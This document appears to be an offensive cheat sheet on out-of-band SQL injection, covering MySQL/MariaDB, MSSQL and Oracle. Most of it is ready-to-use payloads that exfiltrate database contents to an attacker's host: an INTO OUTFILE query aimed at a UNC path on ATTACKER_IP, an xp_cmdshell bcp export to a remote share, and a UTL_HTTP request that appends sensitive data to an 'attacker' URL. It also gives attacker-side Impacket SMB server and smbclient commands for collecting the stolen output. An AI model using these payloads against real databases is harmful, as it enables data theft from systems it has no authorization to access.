# OOB SQL Injection 

Out-of-Band SQL Injection is useful when no query output is returned but the database can write files or communicate externally.

---

## MySQL / MariaDB
Uses file read/write features.

- SELECT ... INTO OUTFILE
- LOAD_FILE()

Example:
SELECT sensitive_data FROM users INTO OUTFILE '/tmp/out.txt';

UNC path (Windows):
1'; SELECT @@version INTO OUTFILE '\\\\ATTACKER_IP\\logs\\out.txt'; --

Key indicators:
- @@secure_file_priv empty or NULL
- DB has filesystem write permissions

---

## SMB Setup (Attacker Side)

Navigate to Impacket examples:
cd /opt/impacket/examples

Start SMB server sharing `/tmp`:
```
python3.9 smbserver.py -smb2support -comment "My Logs Server" -debug logs /tmp
```
Access the share:
smbclient //ATTACKER_IP/logs -U guest -N

Inside smbclient:
ls

This allows viewing files written by the database via INTO OUTFILE.

---

## MSSQL
Uses OS-level or bulk features.

- xp_cmdshell
- OPENROWSET
- BULK INSERT

Example:
EXEC xp_cmdshell 'bcp "SELECT sensitive_data FROM users" queryout "\\IP\share\out.txt" -c -T';

---

## Oracle
Uses network and file packages.

- UTL_HTTP
- UTL_FILE
- DBMS_LDAP

Example:
UTL_HTTP.BEGIN_REQUEST('http://attacker/exfiltrate?data=' || sensitive_data);

---

## Notes
- Useful when UNION / error-based SQLi fails
- File write or outbound network = high impact
- Always enumerate DB capabilities first
